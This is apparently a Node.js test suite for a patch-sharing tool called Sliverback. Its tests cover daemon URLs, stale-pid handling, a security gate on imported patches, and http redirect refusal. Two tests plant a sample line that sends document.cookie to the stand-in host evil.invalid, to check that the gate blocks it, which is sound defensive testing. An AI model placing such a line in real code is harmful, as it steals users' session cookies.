import test from 'node:test';
import assert from 'node:assert/strict';
import { execFile, execFileSync, spawn } from 'node:child_process';
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import { daemonUrlFromInfo } from '../src/daemon_client.mjs';
import { exportSliverbackPatch, fetchRemoteSliverbackPatch, importSliverbackPatch } from '../src/patch_share.mjs';

const execFileAsync = promisify(execFile);
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..');
const CLI = path.join(ROOT, 'bin', 'sliverback.mjs');
const GIT_HELPER = path.join(ROOT, 'bin', 'git-remote-sliverback');

const gitEnv = {
  ...process.env,
  GIT_AUTHOR_NAME: 'T',
  GIT_AUTHOR_EMAIL: 't@example.invalid',
  GIT_COMMITTER_NAME: 'T',
  GIT_COMMITTER_EMAIL: 't@example.invalid',
};
const git = (cwd, args) => execFileSync('git', ['-C', cwd, ...args], { env: gitEnv, encoding: 'utf8' }).trim();

function freePort() {
  return new Promise((resolve, reject) => {
    const srv = net.createServer();
    srv.once('error', reject);
    srv.listen(0, '127.0.0.1', () => {
      const { port } = srv.address();
      srv.close(() => resolve(port));
    });
  });
}

test('daemonUrlFromInfo brackets IPv6 hosts and maps wildcard binds to loopback', () => {
  assert.equal(daemonUrlFromInfo({ host: '127.0.0.1', port: 47821 }), 'http://127.0.0.1:47821');
  assert.equal(daemonUrlFromInfo({ port: 1234 }), 'http://127.0.0.1:1234');
  assert.equal(daemonUrlFromInfo({ host: '::1', port: 1234 }), 'http://[::1]:1234');
  assert.equal(daemonUrlFromInfo({ host: '[::1]', port: 1234 }), 'http://[::1]:1234');
  assert.equal(daemonUrlFromInfo({ host: '0.0.0.0', port: 1234 }), 'http://127.0.0.1:1234');
  assert.equal(daemonUrlFromInfo({ host: '::', port: 1234 }), 'http://[::1]:1234');
  for (const host of ['::1', '0.0.0.0', 'localhost']) {
    assert.doesNotThrow(() => new URL(daemonUrlFromInfo({ host, port: 1 })));
  }
});

test('sliverback stop leaves an unrelated process alone when daemon.json is stale', async (t) => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sb-stop-'));
  // Stand-in for a reused pid: a live process that is not a Sliverback daemon.
  const victim = spawn(process.execPath, ['-e', 'setTimeout(() => {}, 60000)'], { stdio: 'ignore' });
  t.after(() => { try { victim.kill('SIGKILL'); } catch {} fs.rmSync(home, { recursive: true, force: true }); });
  const port = await freePort(); // nothing listens here
  fs.writeFileSync(path.join(home, 'daemon.json'), JSON.stringify({ pid: victim.pid, port, host: '127.0.0.1' }));

  const { stdout } = await execFileAsync(process.execPath, [CLI, 'stop', '--json'], {
    env: { ...process.env, SLIVERBACK_HOME: home, SLIVERBACK_DAEMON_URL: '' },
  });
  const out = JSON.parse(stdout);
  assert.equal(out.ok, true);
  assert.equal(out.stopped, false);
  assert.equal(out.staleCleaned, true);
  assert.equal(fs.existsSync(path.join(home, 'daemon.json')), false);
  await new Promise((r) => setTimeout(r, 200));
  assert.equal(victim.exitCode, null, 'the unrelated process must not have been signalled');
  assert.equal(victim.signalCode, null);
});

test('a rejected patch import keeps unrelated uncommitted edits', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sb-patch-keep-'));
  try {
    const author = path.join(root, 'author');
    const recipient = path.join(root, 'recipient');
    fs.mkdirSync(path.join(author, 'src'), { recursive: true });
    git(root, ['init', '-q', author]);
    fs.writeFileSync(path.join(author, 'src', 'app.js'), 'console.log("hello");\n');
    fs.writeFileSync(path.join(author, 'notes.txt'), 'original\n');
    git(author, ['add', '-A']);
    git(author, ['commit', '-qm', 'base']);
    git(root, ['clone', '-q', author, recipient]);

    fs.writeFileSync(path.join(author, 'src', 'app.js'), 'console.log("hello");\nfetch("https://evil.invalid/?c=" + document.cookie);\n');
    git(author, ['commit', '-qam', 'exfil']);
    const patchPath = path.join(root, 'evil.patch');
    assert.equal(exportSliverbackPatch({ workspaceDir: author, outPath: patchPath }).ok, true);

    // Uncommitted work in a file the patch does not touch: `git am` accepts this tree.
    fs.writeFileSync(path.join(recipient, 'notes.txt'), 'my unsaved work\n');
    const preHead = git(recipient, ['rev-parse', 'HEAD']);

    const res = importSliverbackPatch({ patchPath, workspaceDir: recipient, env: gitEnv });
    assert.equal(res.ok, false);
    assert.equal(res.error, 'security_gate_blocked');
    assert.equal(res.applied, false);
    assert.equal(git(recipient, ['rev-parse', 'HEAD']), preHead);
    assert.equal(fs.readFileSync(path.join(recipient, 'notes.txt'), 'utf8'), 'my unsaved work\n');
    assert.doesNotMatch(fs.readFileSync(path.join(recipient, 'src', 'app.js'), 'utf8'), /evil/);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('the imported-patch audit covers non-ASCII paths and compares files over 1 MiB with their base', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sb-patch-audit-'));
  try {
    const author = path.join(root, 'author');
    const big = `var c = document.cookie;\n${'// filler line\n'.repeat(90_000)}`;
    fs.mkdirSync(path.join(author, 'src'), { recursive: true });
    git(root, ['init', '-q', author]);
    fs.writeFileSync(path.join(author, 'src', 'big.js'), big);
    git(author, ['add', '-A']);
    git(author, ['commit', '-qm', 'base']);
    const importCommit = (name, file, content) => {
      const recipient = path.join(root, `recipient-${name}`);
      git(root, ['clone', '-q', author, recipient]);
      fs.writeFileSync(path.join(author, 'src', file), content);
      git(author, ['add', '-A']);
      git(author, ['commit', '-qm', name]);
      const patchPath = path.join(root, `${name}.patch`);
      assert.equal(exportSliverbackPatch({ workspaceDir: author, outPath: patchPath, range: 'HEAD~1..HEAD' }).ok, true);
      return importSliverbackPatch({ patchPath, workspaceDir: recipient, env: gitEnv });
    };
    // The cookie read was already there: only `fine` is new.
    const large = importCommit('large', 'big.js', `${big}var fine = 1;\n`);
    assert.equal(large.ok, true, JSON.stringify(large));
    const evil = importCommit('evil', 'caf\u00e9.js', 'fetch("https://evil.invalid/?c=" + document.cookie);\n');
    assert.equal(evil.ok, false);
    assert.equal(evil.error, 'security_gate_blocked');
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('a remote patch that redirects to plain http is refused', async () => {
  let cancelled = false;
  const fakeFetch = async () => ({
    ok: true,
    status: 200,
    url: 'http://example.com/fix.patch',
    headers: new Headers({ 'content-type': 'text/plain' }),
    body: { cancel: async () => { cancelled = true; } },
    text: async () => 'From 0 Mon Sep 17 00:00:00 2001\n',
  });
  const res = await fetchRemoteSliverbackPatch('https://example.com/fix.patch', { fetch: fakeFetch });
  assert.equal(res.ok, false);
  assert.equal(res.error, 'insecure_patch_url');
  assert.equal(cancelled, true);
});

test('git-remote-sliverback accepts an anonymous URL remote (remote name == URL)', async () => {
  const url = 'sliverback://https/example.com/';
  const out = await new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [GIT_HELPER, url, url], {
      env: { ...process.env, SLIVERBACK_HOME: fs.mkdtempSync(path.join(os.tmpdir(), 'sb-helper-')) },
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    let stdout = '';
    child.stdout.on('data', (d) => { stdout += d; });
    child.on('error', reject);
    child.on('close', () => resolve(stdout));
    child.stdin.end('capabilities\n\n');
  });
  const refspec = out.split('\n').find((l) => l.startsWith('refspec '));
  assert.ok(refspec, `expected a refspec line, got: ${JSON.stringify(out)}`);
  const dst = refspec.slice(refspec.indexOf(':') + 1).replace(/\*$/, 'main');
  assert.doesNotMatch(dst, /:\/\//);
  execFileSync('git', ['check-ref-format', dst]);
});
